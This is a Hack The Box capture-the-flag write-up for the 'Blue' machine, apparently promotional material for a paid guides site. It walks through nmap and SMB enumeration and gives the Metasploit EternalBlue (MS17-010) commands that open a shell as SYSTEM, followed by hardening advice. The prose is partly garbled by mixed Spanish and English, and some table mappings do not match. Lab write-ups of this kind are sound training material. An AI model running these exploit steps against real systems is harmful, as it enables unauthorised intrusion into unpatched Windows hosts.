# ⚡ SecLabs Playbook: Blue

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Blue** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Blue` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Easy |
| **CVE(s)** | CVE-2017-0144 |
| **Initial Entry** | MS17-010 EternalBlue (SMBv1 Kernel-Level Remote Code Execution) |
| **Escalation Path** | N/A - Direct NT AUTHORITY\SYSTEM Execution from Exploit |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | MS17-010 EternalBlue (SMBv1 Kernel-Level Remote Code Execution) |
| **04** | **Privilege Escalation** | N/A - Direct NT AUTHORITY\SYSTEM Execution from Exploit |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

---

### Executive Technical Overview

Blue is an assessment target Windows Easy exposing SMBv1 vulnerable to MS17-010 (EternalBlue). This vulnerability allows remote code execution (RCE) at kernel level, yielding direct administrative access as NT AUTHORITYSYSTEM without requiring intermediate privilege escalation. This represents the same flaw leveraged by el ransomware WannaCry in 2017.

---

### Phase 1: Reconnaissance & Port Scanning

Initial port scanning using Nmap. Detected 3 puertos TCP principales: **135** (RPC), **139** (NetBIOS), **445** (SMB).

![step_01.png](./images/step_01.png)

The identified host name is **HARIS-PC**:

![step_02.png](./images/step_02.png)

Sistema operativo: **Windows 7** Professional 7601 SP1:

![step_03.png](./images/step_03.png)

---

### Phase 2: Vulnerability Analysis & Attack Surface Mapping

With SMB active on port 445, accessible network shares were enumerated using `smbclient -L //10.10.10.40 -N`. Identified **5 shares** accesibles:

![step_04.png](./images/step_04.png)

### Vulnerability Detection & Verification

Verifying SMB vulnerability posture using `nmap --script smb-vuln-ms17-010 -p 445 10.10.10.40`. Scan Outcome: **vulnerable to MS17-010** (CVE-2017-0144), RCE en SMBv1:

![step_05.png](./images/step_05.png)

---

### Phase 3: Exploitation & Initial Foothold

**Contexto:** Esta es la misma vulnerabilidad que uso el ransomware **WannaCry** (mayo 2017). El exploit EternalBlue fue desarrollado por la NSA y filtrado por Shadow Brokers.

Explotamos con Metasploit:

```
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.10.10.40
set LHOST tun0
run
```

![step_06.png](./images/step_06.png)

---

### Phase 5: Proof of Compromise & Flag Capture

#### User Proof Flag Verification

`C:\Users\haris\Desktop\user.txt`:

![step_07.png](./images/step_07.png)

#### Root / System Proof Flag Verification

`C:\Users\Administrator\Desktop\root.txt`:

![step_08.png](./images/step_08.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **MS17-010 EternalBlue (SMBv1 Kernel-Level Remote Code Execution)** | Disable SMBv1 across all endpoints and enforce SMB signing / encryption via Group Policy Object (GPO). | `powershell -Command "Get-WindowsOptionalFeature -Online -FeatureName SMB1Protocol | Select-Object FeatureName, State"` |
| **N/A - Direct NT AUTHORITY\SYSTEM Execution from Exploit** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (MS17-010 EternalBlue (SMBv1 Kernel-Level Remote Code Execution)) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (N/A - Direct NT AUTHORITY\SYSTEM Execution from Exploit) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
